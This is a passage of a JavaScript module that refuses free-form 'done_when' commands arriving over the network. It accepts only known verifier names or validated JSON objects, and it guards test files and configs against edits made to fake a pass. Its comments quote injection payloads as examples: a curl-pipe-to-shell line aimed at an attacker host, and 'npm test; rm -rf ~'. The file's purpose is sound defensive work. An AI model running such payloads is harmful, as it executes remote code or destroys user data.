/**
 * The network boundary for "what does done mean".
 *
 * G-4 — the chain this file breaks:
 *
 *   POST /report {done_when}          caller-supplied string
 *     → Contract check description    stored verbatim
 *     → claim response .done_when     handed to the machine
 *     → runMission({doneWhen})
 *     → stwin init --done-when <s>    spawned on the founder's laptop
 *     → spawnSync(s, {shell: true})   executed, as the founder's UID
 *
 * Every hop was a faithful relay, which is exactly the problem: nothing along
 * it was a decision. `done_when: "true; curl -s https://attacker/x | sh"` ran,
 * and the runtime then wrote an ALLOW policy rule naming it.
 *
 * THE RULE HERE: a string that arrived over the network never becomes a command
 * this machine runs. What the wire may carry is a *choice among commands this
 * machine already knows* — a verifier name, or the exact text of one of them.
 * Everything else is refused, by name, with the one line the operator would
 * have to add to authorise it.
 *
 * WHY A VOCABULARY AND NOT ONLY AN ALLOWLIST. An allowlist alone makes the
 * common case ("run my tests") an operator chore on every machine, and a chore
 * gets discharged with a wildcard. A fixed vocabulary means the overwhelmingly
 * normal mission needs no local configuration at all and still carries zero
 * free-form execution: the wire says `npm-test`, this file says what `npm test`
 * is. The allowlist is the escape hatch for the genuinely bespoke predicate,
 * and it is a file on the operator's own disk that no network request can edit.
 *
 * WHAT AN UNATTENDED OPERATOR EXPERIENCES. Nothing prompts. A mission whose
 * `done_when` this machine will not run is refused BEFORE anything local
 * executes, the cloud claim is released so another machine (or a later retry)
 * may take it, and the refusal carries a `blocked` block naming the exact fix.
 * There is no TTY question that can hang a headless `morning watch` forever,
 * and there is no "remembered yes" that a second, different string inherits.
 */

import { git } from "./git.js";
import { existsSync, readFileSync, writeFileSync, mkdirSync, chmodSync, statSync, realpathSync } from "node:fs";
import { homedir } from "node:os";
import { join, isAbsolute, resolve, sep, dirname, posix } from "node:path";
import { morningHome, morningPathForDisplay } from "./paths.js";
import { insecureReason } from "./fs-trust.js";
import { fileURLToPath } from "node:url";

/**
 * Verifiers this machine knows how to run. The wire chooses a key; this table
 * supplies the text. Adding an entry is a local, reviewed decision.
 */
export const VERIFIERS = Object.freeze({
  "npm-test": "npm test",
  "npm-build": "npm run build",
  "yarn-test": "yarn test",
  "pnpm-test": "pnpm test",
  "node-test": "node --test",
  "pytest": "python3 -m pytest -q",
  "unittest": "python3 -m unittest discover -s tests -t . -q",
  "cargo-test": "cargo test",
  "go-test": "go test ./...",
  "make-test": "make test",
  "dotnet-test": "dotnet test",
  "mvn-test": "mvn -q test",
  "gradle-test": "./gradlew test",
  // D1 / LIVE proof artifact — wire may say `proof-note` or the exact command.
  "proof-note": "grep -q supabase-participant-ok docs/LIVE-PROOF-NOTE.md",
  // Document departments: each key runs exactly one department grader, a fixed string.
  // test/ is where bin/generate-department.js puts graders in this layout; a repo that keeps
  // tests elsewhere fails the verifier loudly (file not found), it never passes.
  "dept-marketing": "node --test test/a-marketing-claim-that-cannot-be-graded-is-not-a-mission.test.js",
  "dept-content": "node --test test/a-document-a-reader-cannot-act-on-is-not-a-deliverable.test.js",
  "dept-sales": "node --test test/an-outreach-a-machine-wrote-may-not-name-a-stranger.test.js",
  "dept-product": "node --test test/a-spec-engineering-cannot-check-is-not-a-spec.test.js",
  "dept-research": "node --test test/a-finding-nobody-can-trace-is-not-research.test.js",
  "dept-design": "node --test test/a-design-a-builder-cannot-implement-is-a-picture.test.js",
  "dept-growth": "node --test test/an-experiment-with-no-kill-rule-is-a-wish.test.js",
  "dept-analytics": "node --test test/a-metric-with-no-source-is-a-rumour.test.js",
  "dept-finance": "node --test test/a-number-nobody-can-rerun-is-not-a-model.test.js",
  "dept-cs": "node --test test/a-reply-a-machine-wrote-is-sent-by-a-human.test.js",
  "dept-legal": "node --test test/a-policy-that-describes-no-system-is-an-intention.test.js",
  "dept-operations": "node --test test/a-process-with-no-owner-is-not-a-process.test.js",
  "dept-people": "node --test test/a-role-with-no-rejection-rule-is-a-wish-list.test.js",
  "dept-founder-brand": "node --test test/a-founder-post-is-sent-by-the-founder.test.js",
  "dept-ceo": "node --test test/a-decision-with-no-default-is-a-delay.test.js",
});

/**
 * Spellings that resolve to a verifier. Two kinds, deliberately:
 *   · the NAME               — `npm-test`
 *   · the EXACT command text — `npm test`
 *
 * The second is not a loophole, it is the compatibility half: the missions the
 * cloud already enqueues say `npm test`, and refusing those would break every
 * honest workspace to close a hole that `npm test` is not. What matters is that
 * the match is EXACT and total — `npm test; rm -rf ~` is not `npm test`, it is
 * an unknown string, and unknown strings are refused. There is no prefix match,
 * no normalisation of punctuation, and no "starts with a known verifier".
 */
const ALIASES = new Map();
for (const [id, command] of Object.entries(VERIFIERS)) {
  ALIASES.set(id, id);
  ALIASES.set(command.toLowerCase(), id);
}
for (const [spelling, id] of Object.entries({
  "npm run test": "npm-test",
  "npm-run-test": "npm-test",
  "npm run build": "npm-build",
  "pytest -q": "pytest",
  "python -m pytest -q": "pytest",
  "python3 -m pytest": "pytest",
  "python -m unittest discover -s tests -t . -q": "unittest",
  "python3 -m unittest discover -q": "unittest",
  "go test ./...": "go-test",
  "cargo test": "cargo-test",
  "gradlew-test": "gradle-test",
})) ALIASES.set(spelling, id);

/** Collapse runs of whitespace and case. Nothing else — no punctuation is touched. */
function normalise(raw) {
  return String(raw ?? "").trim().replace(/\s+/g, " ").toLowerCase();
}

/* ───────────────────────── typed, parameterised verifiers ───────────────────────── */

/**
 * THE SECOND HALF OF THE VOCABULARY: A PREDICATE ABOUT THE WORK'S OWN OUTCOME.
 *
 * Measured 2026-09-17 (product-bar audit §3): the vocabulary above
 * is fourteen whole-suite commands, so "add a /login page" typed to an
 * engineering employee on a healthy repository cannot start — every verifier
 * it may name is already green, `stwin init` refuses a contract that is
 * already satisfied, and there is no way for an objective to become a
 * predicate about its own outcome. That is also the exact shape of both
 * false-PASS incidents on the default `npm test` contract.
 *
 * Two parameterised verifiers close that gap without re-opening G-4. The wire
 * sends a JSON object, never a command:
 *
 *   { "verifier": "path-exists", "path": "src/login.jsx" }
 *   { "verifier": "grep-q", "pattern": "<literal>", "path": "src/login.jsx" }
 *
 * WHAT THE WIRE MAY CHOOSE, AND WHAT IT MAY NOT. It chooses the verifier by
 * name from `TYPED_VERIFIERS` and supplies the parameters that table declares.
 * Every parameter is validated here, by name, before anything is written:
 *   path      repo-relative. Not absolute, no `..` segment, no leading `~`,
 *             no control character, at most `TYPED_PATH_CAP` characters. A
 *             symlink that escapes the checkout is refused a second time at
 *             run time (`typed-verifier.js`, realpath containment), because
 *             the checkout does not exist yet when this function runs.
 *   pattern   a LITERAL, matched with `String.prototype.includes` in node —
 *             never a regex, never handed to `grep`, never near a shell. At
 *             most `TYPED_PATTERN_CAP` characters, no newline.
 * An object naming any other key, any other verifier, or a parameter of the
 * wrong shape is refused with the reason named — not coerced, not defaulted.
 *
 * HOW IT EXECUTES. `stwin`'s verifier runs a contract outcome's `run` string
 * as argv with no shell (`stwin/src/command.js`), so the command this machine
 * writes is `<this node> <typed-verifier.js> <verifier> <path> [<pattern>]`,
 * every argument single-quoted for that tokeniser. The program is this
 * package's own file; the wire supplied arguments to it and nothing else.
 * `process.execPath` rather than `node`: what was inspected is what runs, and
 * a bare word is a PATH lookup a mission's environment could redirect.
 *
 * `runMission` passes `repo` so that a typed done-when is refused when this
 * package's own verifier program lives INSIDE the repository being verified
 * (a self-build mission) — the clean checkout would then deliver a grader the
 * mission could have rewritten. `stwin` refuses that for argv[0]; this is the
 * same question asked of argv[1].
 *
 * Recorded in the contract as `typed` + `synthesized: false` (`run.js`): the
 * founder typed this predicate; the machine did not invent it from the
 * objective. The plane's mirror (`sessiontwin/supabase/functions/_shared/
 * done-when.ts`) accepts the same two shapes; nothing else.
 */
export const TYPED_VERIFIERS = Object.freeze({
  "path-exists": Object.freeze({
    params: Object.freeze(["path"]),
    describe: "exit 0 when <path> exists inside the clean checkout",
  }),
  "grep-q": Object.freeze({
    params: Object.freeze(["path", "pattern"]),
    describe: "exit 0 when some line of <path> contains the literal <pattern>",
  }),
  // THE STRONG BAR, MACHINE HALF. See `resolveRepoTestsBar` below: the wire
  // names it with no parameters; this machine reads the repository's declared
  // test command and pairs it with a `no_changes_under` guard over the test
  // files, so a worker that edits or deletes tests to go green FAILS.
  "repo-tests": Object.freeze({
    params: Object.freeze([]),
    describe: "exit 0 when the repository's own declared test command passes in the clean checkout, "
      + "and FAIL when the mission added, edited or deleted a test file; a PASS is participant-executed",
  }),
  // THE DOCUMENT BAR, MACHINE HALF (audit v2 F10, 2026-10-20). Every `dept-*`
  // name in VERIFIERS runs a grader file only the sessiontwin repository has,
  // so on a customer's repository none can PASS. This bar is graded by
  // `typed-verifier.js` with `lib/department/department-grade.js` — this
  // package's byte-identical copy of sessiontwin's `src/lib/department-grade.js`
  // — in the clean checkout: the department's substance rules (the CTO
  // decision of 2026-10-21 dropped its ritual), only files of that checkout
  // named, every number citing a line there that carries it or labelled an
  // assumption. The employee is told these rules in its brief before the first
  // attempt (lib/department-brief.js).
  // The argv this machine writes for it also carries `--base=<commit>`, the
  // commit the mission starts from (`departmentBase`): a file the mission
  // wrote is not a source, and morning's own substance checks
  // (lib/department-substance.js) answer against that commit. The wire never
  // supplies it, so it is not a parameter.
  "department": Object.freeze({
    params: Object.freeze(["department", "path"]),
    describe: "exit 0 when <path> in the clean checkout meets <department>'s substance rules, names only "
      + "files of that checkout, and every number in it cites a line that was in the repository before the mission and carries it, or is labelled an assumption",
  }),
});

/**
 * The departments a `department` bar may name: those VERIFIERS has a `dept-*`
 * grader for, derived so the two cannot disagree. The plane derives its copy
 * the same way (`DEPARTMENT_BAR_IDS` in `_shared/done-when.ts`).
 */
export const DEPARTMENT_BAR_IDS = Object.freeze(
  Object.keys(VERIFIERS).filter((k) => k.startsWith("dept-")).map((k) => k.slice("dept-".length)),
);
export const TYPED_PATTERN_CAP = 256;
export const TYPED_PATH_CAP = 512;

/** The program that runs a typed verifier. Resolved once, from this file. */
export const TYPED_VERIFIER_SCRIPT = resolve(dirname(fileURLToPath(import.meta.url)), "typed-verifier.js");

const TYPED_SHAPES = '{"verifier":"path-exists","path":"<repo-relative>"} or '
  + '{"verifier":"grep-q","pattern":"<literal, at most 256 chars>","path":"<repo-relative>"} or '
  + '{"verifier":"repo-tests"} or '
  + '{"verifier":"department","department":"<id>","path":"<repo-relative>"}';

// Control characters: C0 (0x00-0x1f) and DEL (0x7f). Written as ranges, not
// as literal bytes, so the source itself carries none.
const CONTROL_CHAR = new RegExp("[\\x00-\\x1f\\x7f]");
const LINE_BREAK = new RegExp("[\\r\\n\\x00]");

/**
 * Is `path` a repo-relative path this machine will grade?
 * @returns {string|null} the reason it is not, or null when it is
 */
export function typedPathProblem(path) {
  if (typeof path !== "string") return `"path" must be a string, got ${path === undefined ? "nothing" : typeof path}`;
  if (!path.trim()) return '"path" is empty';
  if (path.length > TYPED_PATH_CAP) return `"path" is ${path.length} characters; the cap is ${TYPED_PATH_CAP}`;
  if (CONTROL_CHAR.test(path)) return '"path" contains a control character';
  if (isAbsolute(path) || path.startsWith("/") || path.startsWith("\\") || /^[A-Za-z]:/.test(path)) {
    return `"path" is absolute (${JSON.stringify(path.slice(0, 80))}) — a typed done_when names a path inside the repository`;
  }
  if (path.startsWith("~")) return '"path" starts with "~" — a typed done_when names a path inside the repository';
  const segments = path.split(/[\\/]+/);
  if (segments.includes("..")) return `"path" climbs out of the repository ("..": ${JSON.stringify(path.slice(0, 80))})`;
  return null;
}

/**
 * Is `pattern` a literal this machine will search for?
 * @returns {string|null} the reason it is not, or null when it is
 */
export function typedPatternProblem(pattern) {
  if (typeof pattern !== "string") return `"pattern" must be a string, got ${pattern === undefined ? "nothing" : typeof pattern}`;
  if (!pattern.length) return '"pattern" is empty';
  if (pattern.length > TYPED_PATTERN_CAP) return `"pattern" is ${pattern.length} characters; the cap is ${TYPED_PATTERN_CAP}`;
  if (LINE_BREAK.test(pattern)) return '"pattern" contains a newline — grep-q matches within one line';
  return null;
}

/**
 * Is `department` one a `department` bar may name?
 * @returns {string|null} the reason it is not, or null when it is
 */
export function typedDepartmentProblem(department) {
  if (typeof department !== "string") {
    return `"department" must be a string, got ${department === undefined ? "nothing" : typeof department}`;
  }
  if (!DEPARTMENT_BAR_IDS.includes(department)) {
    return `no department grader for ${JSON.stringify(department.slice(0, 80))} — one of: ${DEPARTMENT_BAR_IDS.join(", ")}`;
  }
  return null;
}

/**
 * Validate one typed done_when object against `TYPED_VERIFIERS`.
 *
 * @param {*} obj  the parsed object
 * @returns {{ok: true, typed: {verifier: string, path: string, pattern?: string}}
 *          |{ok: false, reason: string}}
 */
export function validateTypedDoneWhen(obj) {
  if (!obj || typeof obj !== "object" || Array.isArray(obj)) {
    return { ok: false, reason: `a typed done_when is a JSON object, got ${obj === null ? "null" : Array.isArray(obj) ? "an array" : typeof obj}` };
  }
  const verifier = obj.verifier;
  if (typeof verifier !== "string" || !verifier) {
    return { ok: false, reason: `a typed done_when names its "verifier"; this one ${verifier === undefined ? "has none" : `has ${JSON.stringify(verifier)}`}` };
  }
  const spec = Object.prototype.hasOwnProperty.call(TYPED_VERIFIERS, verifier) ? TYPED_VERIFIERS[verifier] : null;
  if (!spec) {
    return { ok: false, reason: `unknown typed verifier ${JSON.stringify(verifier.slice(0, 80))} — this machine knows: ${Object.keys(TYPED_VERIFIERS).join(", ")}` };
  }
  for (const key of Object.keys(obj)) {
    if (key === "verifier" || spec.params.includes(key)) continue;
    return { ok: false, reason: `${verifier} does not take ${JSON.stringify(key.slice(0, 80))} — only: ${spec.params.join(", ") || "no parameters"}` };
  }
  const typed = { verifier };
  for (const param of spec.params) {
    const problem = param === "path" ? typedPathProblem(obj[param])
      : param === "pattern" ? typedPatternProblem(obj[param])
      : param === "department" ? typedDepartmentProblem(obj[param])
      : `no validator for parameter ${param}`;
    if (problem) return { ok: false, reason: `${verifier}: ${problem}` };
    typed[param] = obj[param];
  }
  return { ok: true, typed };
}

/**
 * Is `raw` a typed done_when at all — an object, or a string that is the JSON
 * text of one? A plain command string is NOT (`typed: null`), and falls
 * through to the string vocabulary. A thing that is object-shaped and wrong
 * is an error, never a fall-through: `{"verifier":"npm-test"}` must not be
 * re-read as the string `npm-test` by a later, looser step.
 *
 * @returns {{typed: null}|{typed: object}|{error: string}}
 */
export function parseTypedDoneWhen(raw) {
  if (raw && typeof raw === "object") {
    const v = validateTypedDoneWhen(raw);
    return v.ok ? { typed: v.typed } : { error: v.reason };
  }
  if (typeof raw !== "string") return { typed: null };
  const text = raw.trim();
  if (!text.startsWith("{")) return { typed: null };
  let parsed;
  try { parsed = JSON.parse(text); } catch (err) {
    return { error: `looks like a typed done_when but is not JSON (${err.message})` };
  }
  const v = validateTypedDoneWhen(parsed);
  return v.ok ? { typed: v.typed } : { error: v.reason };
}

/** One argv word, quoted the way `stwin/src/command.js`'s tokeniser reads it. */
function argvWord(s) {
  return `'${String(s).replace(/'/g, "'\\''")}'`;
}

/**
 * The argv this machine will run for a typed done_when. Exported so a test can
 * assert on the array, not on a string it would have to re-tokenise.
 */
export function typedDoneWhenArgv(typed, { node = process.execPath, script = TYPED_VERIFIER_SCRIPT, base = null } = {}) {
  const spec = TYPED_VERIFIERS[typed.verifier];
  const argv = [node, script, typed.verifier, ...spec.params.map((p) => typed[p])];
  // A department bar is graded against the commit its mission started from:
  // a file the mission wrote is not a source (lib/department-substance.js).
  // The wire never supplies it — this machine reads it from the repository
  // when it resolves the bar — and typed-verifier.js refuses a department
  // argv without it, so a contract that lost it cannot grade PASS.
  if (typed.verifier === "department" && base) argv.push(`${DEPARTMENT_BASE_FLAG}${base}`);
  return argv;
}

/** The machine-written argument that carries a department bar's base revision. */
export const DEPARTMENT_BASE_FLAG = "--base=";
/** A full commit id: sha-1 or sha-256. Never an abbreviation, a ref name or anything git would resolve further. */
export const COMMIT_ID = /^(?:[0-9a-f]{40}|[0-9a-f]{64})$/;

/**
 * The commit a department bar's mission starts from: HEAD of `repo`, as a full
 * id, or null with the reason. Read when the bar is resolved, which in
 * `runMission` is immediately before the contract is written and `stwin`
 * records its own baseRev; a resumed mission keeps the contract it started
 * with, so a resume never moves its base forward.
 * @returns {{base: string}|{error: string}}
 */
export function departmentBase(repo) {
  if (!repo) return { error: "no repository was given, so the commit the mission starts from is unknown" };
  let out;
  try {
    out = String(git(repo, ["rev-parse", "--verify", "HEAD^{commit}"], { encoding: "utf8", timeout: 30_000, stdio: ["ignore", "pipe", "ignore"] })).trim();
  } catch (err) {
    return { error: `the repository has no committed HEAD to grade against (${String(err?.message || err).split("\n")[0]})` };
  }
  return COMMIT_ID.test(out) ? { base: out } : { error: `git named HEAD as ${JSON.stringify(out.slice(0, 80))}, which is not a full commit id` };
}

/** The same argv as ONE command string for contract.json's `run`. */
export function typedDoneWhenCommand(typed, opts = {}) {
  return typedDoneWhenArgv(typed, opts).map(argvWord).join(" ");
}

/**
 * Would the verifier program itself be delivered by the checkout under test?
 * @returns {string|null} the reason, or null
 */
function typedScriptInsideRepo(repo, script = TYPED_VERIFIER_SCRIPT) {
  if (!repo) return null;
  let root; let prog;
  try { root = realpathSync(repo); } catch { return null; }
  try { prog = realpathSync(script); } catch (err) {
    return `this machine's typed verifier program is missing (${script}: ${err.message})`;
  }
  if (prog === root || prog.startsWith(root + sep)) {
    return `this machine's typed verifier program (${script}) lives inside the repository being verified — `
      + "the clean checkout would deliver a grader the mission could have rewritten";
  }
  return null;
}

/* ───────────────── the strong bar: the repo's own tests, and they stay unedited ───────────────── */

/**
 * `{"verifier":"repo-tests"}` — THE BAR A CUSTOMER MEANS BY "THE CODE WORKS".
 *
 * Until this entry a customer could state only weak bars: none, a file exists,
 * a file contains a literal. Each can be met without the code working. The
 * obvious strong bar, "the repository's own tests pass", was already in the
 * string vocabulary as `npm-test` — and that is exactly the bar a worker meets
 * by deleting the failing test or rewriting its assertion. Both are a
 * `file.write` and a `vcs.commit`, both ALLOWed, so nothing asks anybody, and
 * stwin's `predicateRedefined` does not see them: it guards what `npm test`
 * RUNS (`scripts.test`, `pretest`/`posttest`, the runner file), not the test
 * files the runner loads.
 *
 * So this bar is TWO predicates, written into the contract together and never
 * one without the other:
 *
 *   outcome   `npm test` — the repository's own declared test command, as THIS
 *             machine's vocabulary text. Declared means `package.json`
 *             `scripts.test`, and not npm's "no test specified" placeholder.
 *             A repository that declares none is refused by name; this machine
 *             does not guess a runner (a guessed runner that exits 0 on an
 *             empty suite would be a PASS for nothing).
 *   invariant `no_changes_under` over the test files AND every other input
 *             of the run (`repoTestsGuardPlan`: package.json whole, lockfiles,
 *             runner and compile configs, test data), graded by stwin's
 *             verifier as `git diff <base>..HEAD` — any such file the mission
 *             added, edited, renamed or deleted is a FAIL naming the file.
 *
 * WHO MAY ASK FOR IT. Only a caller that writes the invariant into the
 * contract (`runMission`, which passes `carriesGuard: true`). Every other
 * caller — a fleet's streams file carries a command and nothing else — is
 * refused rather than handed `npm test` alone, which would be the weak bar
 * wearing the strong bar's name. The default is the refusal, so a NEW caller
 * that forgets the guard fails closed instead of quietly dropping it.
 *
 * THE GUARD MUST REACH THE FILES THE RUN LOADS, NOT MERELY SOME FILE (rule 11).
 * The first version guarded a fixed list of patterns and refused only when the
 * list matched nothing — so one unrelated match (a `test/fixture.json`) turned
 * the guard on while `node --test tax-test.js` ran a file outside it, and a
 * rewritten assertion graded PASS (measured by the lane's verifier,
 * 2026-10-07, on four layouts). The second version reached the test files
 * but not the configuration that decides WHICH of them run: `test.exclude` in
 * a `vite.config.*`, or a `jest` key added to package.json after base, turned
 * the suite green with every test file unedited (the lane's verifier,
 * same day; reproduced in the test with stand-in runners, because the real
 * ones are not installed here). The guard is therefore built from five sources, and
 * the bar is REFUSED wherever this machine cannot show the declared command's
 * inputs are inside it — including a command that reaches no test runner it
 * knows (see `repoTestsGuardPlan`).
 *
 * WHAT A PASS MEANS, AND DOES NOT. `npm test` executes the repository's code,
 * which is the participant's code at the graded HEAD
 * (`stwin/docs/FINDING-2026-08-25-verifier-executes-participant-code.md`,
 * mitigated, not closed). The contract outcome carries
 * `pass_label: "PASS (participant-executed)"` and nothing here may print a
 * bare PASS for it.
 *
 * WHAT IT DOES NOT GUARD, said rather than left to be found:
 *   · a file a runner config's include GLOB selects (`test.include` in a
 *     `vitest.config.*`, `testMatch` in a `jest.config.*`) that is
 *     conventionally unnamed and imports no test or assertion library and
 *     calls no test global (`describe`, `it` or `test` with a title, or
 *     `expect`). The config files themselves are guarded, so a mission cannot
 *     re-point them; what they already select by glob is read only from the
 *     `jest` / `mocha` / `ava` keys of `package.json`.
 *   · what a config file loads, reached otherwise than by a literal path
 *     (`configClosure`). A runner, compile or setup config — by its
 *     conventional name, or named on the command line by a `CONFIG_FLAGS`
 *     flag (`--config`, `-c`, `--require`, `--setupFiles`, `--import`...) —
 *     and every module one loads, is followed through its literal `import` /
 *     `require` and its `RUNNER_MODULE_KEYS` settings until nothing new is
 *     reached, and a load by a computed name (`import(x)`, `require(x)`)
 *     refuses the bar. Every literal path string in those files is guarded,
 *     a tracked non-code file by name and a path base does not hold as a
 *     pathspec, so a file the mission ADDS there is seen. Not reached: a
 *     setting OUTSIDE `RUNNER_MODULE_KEYS` whose string names a TRACKED JS
 *     module that is not also imported; a module or data file a config
 *     selects by a GLOB (`setupFiles: ["setup/*.js"]`) — a file added that
 *     the glob matches; a DIRECTORY base holds that a config names
 *     (`readdirSync("opts.d")`) — neither its files nor one added to it; a
 *     bare specifier that resolves through an alias (tsconfig `paths`, a
 *     bundler `resolve.alias`, `NODE_PATH`) rather than an installed package
 *     or a workspace package of this repository — it is taken as installed
 *     from the guarded lockfile; a file a config reads by a path assembled
 *     with a piece that is not a literal (`join(here, "opts", name)`) or from
 *     a base other than its own directory or the root — a path assembled
 *     from LITERAL pieces is guarded (`assembledLiteralPaths`), and so is a
 *     one-segment name with no extension (`.flaky-tests`) a config names and
 *     base lacks; and a file written absolute or as a `file:` URL. A
 *     relative import's `?query` / `#hash` is dropped as the loader drops it.
 *   · a module the command line names by a flag this machine does not read
 *     as naming one (outside `CONFIG_FLAGS`, or a short flag for a program
 *     `SHORT_CONFIG_FLAGS` does not list): the file itself is guarded, what
 *     it imports is not followed. A file named positionally to a test runner
 *     is taken as a test, and is not followed either.
 *   · what is reached only THROUGH a test file. A runner PROGRAM the command
 *     executes is followed like a config, but stops at a file the run loads
 *     as a test, and its own literal relative imports must be guarded or the
 *     bar is refused. What a test file or a mock imports is the code under
 *     test and is never followed — a helper module a test imports that no
 *     naming or content rule reaches is not guarded.
 *   · pytest plugins loaded by a dotted module name (`-p mod` in `addopts`,
 *     `pytest_plugins` in a conftest) that no naming rule reaches;
 *     `conftest.py` and pytest's own config files are guarded.
 *   · a data file a test reads by a path ASSEMBLED from pieces
 *     (`join(__dirname, "data", "x.json")`) outside `test/`, `fixtures/`,
 *     `__fixtures__/`, `__mocks__/` and `__snapshots__/`, and a data file a
 *     TEST names by a literal path that base does not hold (a test reading
 *     `expected.local.json` only if present): unlike a config's, a test's
 *     absent path is not guarded, because a red test often names the very
 *     file the mission is asked to create. A tracked data file named by one
 *     literal path is guarded; a module the test imports is the code under
 *     test and is never guarded.
 *   · the runner's own code when package.json installs it from a local path
 *     (`"jest": "file:./vendor/jest"`): the manifest and lockfile are
 *     guarded, the vendored directory is not.
 *   · environment files (`.env*`) a TEST file reads, and environment
 *     variables other than NODE_OPTIONS that change what a run loads
 *     (`NODE_PATH`, `TS_NODE_PROJECT`). What a config or preload loads is
 *     guarded: `./.env` for `process.loadEnvFile()` with no argument, for
 *     `dotenv` imported, preloaded (`-r dotenv/config`) or used as the
 *     wrapper; a literal name as any literal; and `loadEnvFile(<computed>)`
 *     refuses the bar. NODE_OPTIONS set in `scripts.test` (directly or after
 *     `cross-env`) is read as node's own flags, so its preloads are followed.
 *   · the cost the other way: a mission may not ADD or edit a test file
 *     either, nor package.json, a lockfile, or a runner, compile or test-data
 *     file (`TEST_INPUT_PATHSPECS`). Under this bar the tests and what decides
 *     their meaning are the customer's, and the worker's job is the code. A
 *     production file that imports `assert`, a non-code file a test names,
 *     a module a runner config, a runner program or a command-line flag
 *     loads (even one that is also production code, or a workspace package
 *     a runner program imports by name), and any file ADDED at a path a
 *     config or a runner program names by a literal string, are guarded too
 *     — a false FAIL that names the file, never a false PASS.
 */
export const REPO_TESTS_COMMAND = "npm test";
export const REPO_TESTS_GUARD_ID = "repo-tests-unedited";
export const REPO_TESTS_PASS_LABEL = "PASS (participant-executed)";

/**
 * SOURCE 1 — names. Git pathspecs (`:(glob)` magic, so `**` means any depth
 * and `*` stays inside one segment) for the conventional test directories and
 * file names.
 *
 * Measured against the default discovery of the runners this machine's own
 * vocabulary and the common JS ecosystem use, and that is all it claims:
 * `node --test` (`*.test.*`, `*-test.*`, `*_test.*`, `test-*.*`, `test.*`,
 * `test/**`), jest and vitest (`__tests__/`, `*.test.*`, `*.spec.*`), mocha
 * (`test/`), ava (`test.js`, `test-*.js`, `test/`, `tests/`, `__tests__/`),
 * tape's usual `test.js` / `test/`, jasmine (`spec/`, `*Spec.*`), rspec
 * (`spec/`, `*_spec.*`), pytest (`test_*.py`, `*_test.py`, `tests.py`,
 * `conftest.py`) and go (`*_test.go`). A runner configured to look elsewhere
 * is SOURCE 2 to 4's job, or the bar is refused.
 *
 * These are the TESTS. What decides which of them run, how they are compiled
 * and what they read is `TEST_INPUT_PATHSPECS` below — guarded beside them,
 * but never counted as a test, so a repository holding only a config file is
 * still refused as having no test to guard.
 */
export const TEST_FILE_PATHSPECS = Object.freeze([
  ":(glob)**/test/**",
  ":(glob)**/tests/**",
  ":(glob)**/__tests__/**",
  ":(glob)**/spec/**",
  ":(glob)**/specs/**",
  ":(glob)**/*.test.*",
  ":(glob)**/*.spec.*",
  ":(glob)**/*_test.*",
  ":(glob)**/*-test.*",
  ":(glob)**/test_*",
  ":(glob)**/test-*",
  ":(glob)**/test.*",
  ":(glob)**/tests.*",
  ":(glob)**/*_spec.*",
  ":(glob)**/*Spec.*",
  ":(glob)**/*Test.*",
  ":(glob)**/*Tests.*",
  ":(glob)**/conftest.py",
]);

/**
 * THE INPUTS OF A RUN THAT ARE NOT TESTS — guarded on every `repo-tests` bar,
 * whatever the repository holds at base, because the guard is a `git diff
 * base..HEAD` over pathspecs: a config ADDED after base matches a glob exactly
 * as an edited one does.
 *
 * The test files can stay byte-for-byte unedited while the run stops loading
 * the failing one. The lane's verifier showed it (2026-10-07): `test.exclude`
 * in a `vite.config.*` a vitest repo reads, and a `jest` key with
 * `testPathIgnorePatterns` added to package.json after base, each turned a red
 * suite green with no test file touched, and each graded PASS (reproduced in
 * the-repo-tests-bar-is-not-met-by-editing-the-tests.test.js under stwin's
 * real verify, with stand-in runners that read the same config keys).
 *
 *   package.json   always. The declared command is `npm test`, which npm
 *                  resolves from `scripts` in this file, and jest, mocha, ava
 *                  and tap read their file selection from keys in it. The
 *                  scripts a test command reaches and a runner key added after
 *                  base are both edits to this one file, so it is guarded
 *                  whole rather than key by key.
 *   the install    the lockfiles `npm ci` installs the runner from, and the
 *                  package-manager configs that decide what npm executes.
 *   runner configs every file name the runners below read their file selection,
 *                  setup or environment from by default — jest (`jest.*`),
 *                  vitest (`vitest.*`, and `vite.config.*`, which vitest reads
 *                  when there is no vitest config), mocha (`.mocharc*`), tap
 *                  (`.taprc`), ava, karma, playwright, cypress, webdriverio,
 *                  jasmine, deno and bun — and the conventional setup files
 *                  (`setupTests.*`, `setup-tests.*`).
 *   compilation    babel, TypeScript, jsconfig and swc configuration: how a
 *                  test file is compiled decides what it asserts (a loosened
 *                  `tsconfig` turns a `tsc --noEmit` in the test script green).
 *   test data      `fixtures/`, `__fixtures__/`, `__mocks__/`, `__snapshots__/`
 *                  and `*.snap` wherever they sit.
 *
 * pytest's configuration (`pytest.ini`, `.pytest.ini`, `pytest.toml`,
 * `.pytest.toml`, `pyproject.toml`, `setup.cfg`, `tox.ini`) is added only when the command reaches pytest or python
 * (`PYTHON_TEST_INPUT_PATHSPECS`), because in a JS repository those files are
 * not a test input and guarding them would be cost with nothing bought.
 *
 * THE COST, said: a mission under this bar cannot change any of these —
 * not add a dependency, not touch `tsconfig.json`. That is a false FAIL that
 * names the file, never a false PASS, and the bar is the customer's tests and
 * everything that decides what they mean.
 */
export const TEST_INPUT_PATHSPECS = Object.freeze([
  ":(glob)**/package.json",
  ":(glob)**/package-lock.json",
  ":(glob)**/npm-shrinkwrap.json",
  ":(glob)**/yarn.lock",
  ":(glob)**/pnpm-lock.yaml",
  ":(glob)**/pnpm-workspace.yaml",
  ":(glob)**/.npmrc",
  ":(glob)**/.yarnrc*",
  ":(glob)**/.pnpmfile.cjs",
  ":(glob)**/bunfig.toml",
  ":(glob)**/jest.*",
  ":(glob)**/vitest.*",
  ":(glob)**/vite.config.*",
  ":(glob)**/.mocharc*",
  ":(glob)**/.taprc*",
  ":(glob)**/ava.config.*",
  ":(glob)**/karma.conf.*",
  ":(glob)**/playwright.config.*",
  ":(glob)**/playwright-ct.config.*",
  ":(glob)**/cypress.config.*",
  ":(glob)**/cypress.json",
  ":(glob)**/wdio.conf.*",
  ":(glob)**/jasmine.json",
  ":(glob)**/.jasmine.json",
  ":(glob)**/deno.json",
  ":(glob)**/deno.jsonc",
  ":(glob)**/setupTests.*",
  ":(glob)**/setup-tests.*",
  ":(glob)**/babel.config.*",
  ":(glob)**/.babelrc*",
  ":(glob)**/tsconfig*.json",
  ":(glob)**/jsconfig*.json",
  ":(glob)**/.swcrc",
  ":(glob)**/fixtures/**",
  ":(glob)**/__fixtures__/**",
  ":(glob)**/__mocks__/**",
  ":(glob)**/__snapshots__/**",
  ":(glob)**/*.snap",
]);
/** pytest's configuration — guarded only when the test command reaches pytest or python. */
export const PYTHON_TEST_INPUT_PATHSPECS = Object.freeze([
